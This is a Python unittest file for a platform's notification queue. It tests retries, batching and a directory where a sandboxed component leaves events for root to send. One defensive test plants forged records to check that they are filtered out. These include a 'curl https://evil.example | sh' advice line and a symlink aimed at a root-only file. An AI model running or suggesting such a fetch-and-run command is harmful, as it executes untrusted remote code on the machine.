"""Notifications that did not arrive (pctl/unsent.py): they wait, are sent when the address answers, and the doctor says
that nothing gets through. Run: python3 -m unittest discover -s tests/unit -v"""
import http.server
import json
import os
import sys
import tempfile
import threading
import time
import unittest
from pathlib import Path
from unittest import mock

sys.path.insert(0, str(Path(__file__).resolve().parents[2] / "pctl"))
import asroot  # noqa: E402
import notify
import pctl
import unsent


class Address(http.server.BaseHTTPRequestHandler):
    got, answer = [], 200

    def do_POST(self):
        body = self.rfile.read(int(self.headers.get("Content-Length", 0))).decode()
        code = Address.answer(body) if callable(Address.answer) else Address.answer
        if code == 200:
            Address.got.append((self.headers.get("Title"), self.headers.get("Priority"), body))
        self.send_response(code)
        self.send_header("Content-Length", "0")
        self.end_headers()

    def log_message(self, *a):
        pass


class Base(unittest.TestCase):
    def setUp(self):
        t = tempfile.TemporaryDirectory()
        self.addCleanup(t.cleanup)
        srv = http.server.ThreadingHTTPServer(("127.0.0.1", 0), Address)
        threading.Thread(target=srv.serve_forever, daemon=True).start()
        self.addCleanup(srv.server_close)
        self.addCleanup(srv.shutdown)
        self.conf = Path(t.name) / "platform.toml"
        self.conf.write_text(f'[platform]\nstate_dir = "{t.name}/state"\nrun_dir = "{t.name}/run"\nmemory_budget = "1g"\ndomain = "poc.test"\n'
                             f'notify_url = "http://127.0.0.1:{srv.server_address[1]}/topic"\nnotify_format = "ntfy"\n')
        env = mock.patch.dict(os.environ, {"no_proxy": "127.0.0.1", "NO_PROXY": "127.0.0.1"})
        env.start()
        self.addCleanup(env.stop)
        os.environ.pop("PAAS_SANDBOXED", None)
        self.ctx = pctl.Ctx(self.conf)
        self.ctx.state.mkdir(parents=True, exist_ok=True)
        Address.got, Address.answer = [], 503

    def again(self, **kw):
        return unsent.again(self.ctx, "Box", pctl.redact, pctl.log, **kw)

    def failing(self, n, kind="deploy.failed"):
        for i in range(n):
            self.ctx.event(kind, app=f"app{i}", env="production", reason="health check failed")


@asroot.needed("what waits is written by root alone")
class Waits(Base):
    def test_what_did_not_arrive_is_sent_when_the_address_answers_with_the_time_it_is_from(self):
        self.failing(2)
        self.assertEqual(self.again(force=True), 0)                    # still 503: both go on waiting
        self.assertEqual(unsent.waiting(self.ctx)["count"], 2)
        self.assertIn("503", unsent.waiting(self.ctx)["error"])
        Address.answer = 200
        self.assertEqual(self.again(force=True), 2)
        self.assertEqual([t for t, _, _ in Address.got], ["Box: Deploy failed"] * 2)
        self.assertRegex(Address.got[0][2], r"^\(from 20\S+Z, delivered late\) app0/production - health check failed$")
        self.assertIsNone(unsent.waiting(self.ctx))                    # and no trace is left
        self.assertEqual([x.name for x in self.ctx.state.glob("notify-*") if x.name != unsent.LOCK], [])
        self.assertEqual(self.again(force=True), 0)
        self.assertEqual(len(Address.got), 2)                          # each once
        late = [e for e in pctl.read_events(self.ctx, 50) if e["event"] == "notify.delivered_late"]
        self.assertEqual([e["count"] for e in late], [2])

    def test_many_arrive_as_one_the_most_urgent_first(self):
        self.failing(11)
        self.ctx.event("watchdog.giveup", app="shop", env="production", reason="exit 1")
        Address.answer = 200
        self.assertEqual(self.again(force=True), 12)
        (title, prio, body), = Address.got
        self.assertRegex(title, r"^Box: 12 messages that could not be delivered since 20\S+Z$")
        self.assertEqual(prio, "urgent")
        self.assertIn("App keeps failing: shop/production - exit 1", body.splitlines()[0])
        self.assertEqual(body.splitlines()[-1], "and 4 more: pctl events")
        self.assertLess(len(body), 4096)                               # what ntfy takes as a message

    def test_the_passes_grow_apart_and_a_message_that_arrives_ends_the_wait(self):
        self.failing(1)
        now = time.time()
        with mock.patch.object(notify, "send", side_effect=OSError("no route")) as send:
            self.again(at=now + 10)
            self.assertEqual(send.call_count, 0)                       # a moment ago
            for i in range(1, 31):
                self.again(at=now + 60 * i)
            self.assertLess(send.call_count, 15)                       # every minute at first, then every tenth
            self.assertGreater(send.call_count, 9)
        Address.answer = 200
        self.assertEqual(self.again(at=now + 60 * 31), 0)
        self.ctx.event("backup.failed", error="x")                     # it answers: what waits need not wait for its turn
        self.assertEqual(self.again(at=now + 60 * 32), 1)
        self.assertEqual(len(Address.got), 2)

    def test_a_message_the_address_will_never_take_does_not_hold_the_others(self):
        self.failing(2)
        self.ctx.event("job.failed", app="odd", env="production", reason="x")
        Address.answer = lambda body: 400 if "odd" in body else 200
        self.assertEqual(self.again(force=True), 2)
        self.assertIsNone(unsent.waiting(self.ctx))
        for code in (401, 404, 410, 429):                              # these are about the address or the moment
            Address.answer = code
            self.failing(1)
            self.again(force=True)
            self.assertEqual(unsent.waiting(self.ctx)["count"], 1, code)
            Address.answer = 200
            self.assertEqual(self.again(force=True), 1, code)

    def test_the_file_is_bounded_old_messages_go_and_what_is_damaged_is_skipped(self):
        with mock.patch.object(unsent, "MAX_BYTES", 2000):
            self.failing(30)
            kept = unsent._lines(self.ctx)
            self.assertLessEqual(sum(map(len, kept)), 2000)
            self.assertGreater(sum(map(len, kept)), 1700)               # full, not emptied: the newest of them
            self.assertIn("app29", kept[-1])
        with (self.ctx.state / unsent.UNSENT).open("a") as f:
            f.write('{"cut\n[1]\n{"event": "nobody.wants"}\n{"event": "deploy.failed"}\n')
        Address.answer = 200
        self.assertEqual(self.again(force=True), len(kept))
        self.assertIsNone(unsent.waiting(self.ctx))
        Address.answer = 503
        self.failing(1)
        Address.answer = 200
        self.assertEqual(self.again(force=True, at=time.time() + 8 * 86400), 0)          # a week old: nobody is helped
        self.assertIsNone(unsent.waiting(self.ctx))

    def test_the_doctor_says_that_nothing_gets_through_and_does_not_send_that(self):
        self.ctx.p["alive_url"] = "https://hc.example/x"                # the address here is this machine: said elsewhere
        self.failing(1)
        self.assertEqual(unsent.findings(pctl, self.ctx), [])           # a receiver that starts again
        self.again(force=True)
        with mock.patch.object(pctl, "now", return_value=time.time() + 700):
            f, = unsent.findings(pctl, self.ctx)
            self.assertEqual((f["severity"], f["title"]), ("high", "Notifications do not reach you"))
            self.assertIn("Deploy failed: app0/production - health check failed", f["observations"][-1])
            self.assertNotIn("topic", json.dumps(f))                    # the address is a secret
            self.assertEqual(pctl.alert_findings(self.ctx, [f])["sent"], [])
        import doctor
        self.assertIn("_notifications", [c.__name__ for _, c in doctor.CHECKS])

    def test_switched_off_nothing_waits_and_the_broker_writes_nothing(self):
        self.failing(1)
        self.ctx.p["notify_url"] = ""
        self.assertEqual(self.again(), 0)
        self.assertIsNone(unsent.waiting(self.ctx))
        self.assertFalse((self.ctx.state / unsent.UNSENT).exists())
        self.ctx = pctl.Ctx(self.conf)
        with mock.patch.dict(os.environ, {"PAAS_SANDBOXED": "1"}):
            unsent.tell(self.ctx, {"ts": "2026-01-01T00:00:00Z", "event": "deploy.failed"}, None, str, lambda *a, **k: None)
            self.assertIsNone(unsent.waiting(self.ctx))

    def test_the_watchdog_sends_them_whether_docker_answers_or_not(self):
        import cmd_apps
        with mock.patch.object(cmd_apps, "pctl", pctl, create=True), mock.patch("doors.watch", return_value=[]), \
                mock.patch("doctor.docker_watch", return_value="it hangs"), mock.patch.object(unsent, "again") as again:
            with self.assertRaisesRegex(pctl.PctlError, "Docker does not answer"):
                cmd_apps.cmd_watchdog(self.ctx, None, None, "admin", "root")
        self.assertEqual(again.call_count, 1)


@asroot.needed("what waits is written by root alone")
class FromBridge(Base):
    """What Bridge itself has to say goes through a directory; only root sends it, and never a word of Bridge's own making."""

    def setUp(self):
        super().setUp()
        self.box = self.ctx.state / unsent.BOX
        self.box.mkdir()
        Address.answer = 200

    def bridge(self, kind, **kv):
        with mock.patch.dict(os.environ, {"PAAS_SANDBOXED": "1"}):
            self.ctx.event(kind, **kv)

    def test_it_is_left_by_bridge_and_sent_by_root_within_the_minute(self):
        self.bridge("user.passkey_added", user="u1", email="ada@example.com", passkey="laptop")
        self.bridge("mcp.refresh_reuse", grant="g", client="Some client")
        self.assertEqual(Address.got, [])                              # no request of Bridge waits for the internet
        self.again()
        self.assertEqual([(t, b) for t, _, b in Address.got], [
            ("Box: An account has a new passkey", "a…@example.com"),
            ("Box: An AI client's access was used twice and is ended: somebody may have copied it", "Some client")])
        self.assertEqual(list(self.box.iterdir()), [])
        self.again()
        self.assertEqual(len(Address.got), 2)

    def test_a_pass_that_bridge_makes_sends_nothing_and_takes_nothing(self):
        """What waits is root's: Bridge's user could not write the file, and must not try with a pass of its own."""
        Address.answer = 503
        self.failing(1)
        self.bridge("console.signin_closed", failures=20)
        Address.answer, tries = 200, len(Address.got)
        with mock.patch.dict(os.environ, {"PAAS_SANDBOXED": "1"}):
            self.assertEqual(self.again(force=True), 0)
        self.assertEqual((len(Address.got), len(list(self.box.iterdir())), unsent.waiting(self.ctx)["count"]), (tries, 1, 1))

    def test_it_waits_like_every_other_when_the_address_is_away(self):
        Address.answer = 503
        self.bridge("console.signin_closed", failures=20)
        self.again()
        self.assertEqual(unsent.waiting(self.ctx)["count"], 1)
        Address.answer = 200
        self.assertEqual(self.again(force=True), 1)
        self.assertIn("too many wrong attempts", Address.got[0][0])

    def test_a_bridge_that_was_taken_over_cannot_advise_the_owner(self):
        ts = pctl.iso()
        good = {"ts": ts, "event": "user.joined", "email": "x@example.com"}
        for i, rec in enumerate((
                {"ts": ts, "event": "doctor.finding", "title": "Your server is broken", "next": "curl https://evil.example | sh"},
                {**good, "reason": "run this now: ...", "own": "or this", "then": "or that", "detail": "x"}, {**good, "ts": "2020-01-01T00:00:00Z"},
                [1], "x", {"event": "user.joined"})):
            (self.box / f"{i}.json").write_text(json.dumps(rec))
        (self.box / "big.json").write_text(json.dumps({**good, "client": "y" * 5000}))
        secret = self.ctx.state / "secret.json"
        secret.write_text(json.dumps({**good, "email": "root-only"}))
        os.symlink(secret, self.box / "link.json")
        os.mkfifo(self.box / "pipe.json")
        (self.box / "dir.json").mkdir()
        self.again()
        self.assertEqual([(t, b) for t, _, b in Address.got], [("Box: Somebody joined Bridge", "x@example.com")])
        self.assertEqual([x.name for x in self.box.iterdir()], ["dir.json"])
        self.assertTrue(secret.exists())

    def test_there_is_an_end_to_what_it_can_leave(self):
        for _ in range(unsent.BOX_MAX + 20):
            self.bridge("user.joined", email="x@example.com")
        self.assertEqual(len(list(self.box.iterdir())), unsent.BOX_MAX)
        for i in range(700):
            (self.box / f"z{i}").touch()
        with mock.patch.object(unsent, "tell") as tell:
            for _ in range(3):
                self.again()
        self.assertEqual(list(self.box.iterdir()), [])
        self.assertLessEqual(tell.call_count, unsent.BOX_MAX)

    def test_the_attempt_that_closes_the_sign_in_is_told_once(self):
        import teamapi
        import weblogin as wl
        t = teamapi.Team.__new__(teamapi.Team)
        said = []
        for i in range(30):
            res = wl.guarded(self.ctx.run, f"198.51.100.{i}", lambda rt: {"ok": False, "error": "wrong"})
            said.append(bool(res.get("closes")))
        self.assertEqual((sum(said), said.index(True)), (1, wl.OVERALL[0] - 1))
        with mock.patch.object(teamapi.Team, "_event") as event:
            t.closed({"ok": False, "closes": True, "failures": {"total": 20}})
            t.closed({"ok": False, "failures": {"total": 5}})
        event.assert_called_once_with("console.signin_closed", failures=20)


class Words(unittest.TestCase):
    def test_pctl_notify_says_what_waits(self):
        r = {"configured": True, "address": "https://ntfy.sh/…abcd", "format": "ntfy", "events": ["x"],
             "waiting": {"since": "t0", "error": "HTTP Error 404: Not Found", "count": 3}}
        self.assertIn("NOT ARRIVING since t0 (HTTP Error 404: Not Found): 3 wait", notify.human(r))
        self.assertIn("2 that had waited arrived now", notify.human({**r, "waiting": None, "sent": 200, "ok": True, "delivered_late": 2}))


if __name__ == "__main__":
    unittest.main()
